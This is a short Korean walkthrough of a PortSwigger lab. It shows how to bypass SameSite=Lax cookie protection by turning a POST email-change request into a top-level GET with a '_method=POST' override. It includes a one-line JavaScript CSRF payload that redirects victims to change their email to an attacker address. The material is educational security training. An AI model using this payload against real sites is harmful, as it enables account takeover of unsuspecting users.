# 메서드 오버라이드로 SameSite Lax 우회하기

- 원문: [Lab](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-lax-bypass-via-method-override)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

SameSite Lax 쿠키를 메서드 오버라이드로 우회.

## 풀이

세션 쿠키에 SameSite 지정이 없어 기본 **Lax**가 적용된다. Lax는 top-level GET에 쿠키를 보내므로, POST를 GET + 메서드 오버라이드로 바꾼다.

1. 이메일 변경 `POST /my-account/change-email`에 예측 불가 토큰이 없고, 로그인 응답이 SameSite를 지정하지 않음(=Lax 기본) 확인.
2. Repeater에서 "Change request method"로 GET으로 바꿔도 동작하는지 확인. 서버가 메서드 오버라이드(`_method`)를 지원하면 이를 사용.
3. top-level 네비게이션을 일으키는 익스플로잇:

```html
<script>
document.location = "https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email?email=attacker@evil.net&_method=POST";
</script>
```

4. 이메일을 내 것과 다르게 두고 전달.

## 포인트

- SameSite=Lax 기본은 cross-site GET(top-level)에 쿠키를 보낸다. POST를 GET+오버라이드로 바꿔 Lax를 우회.
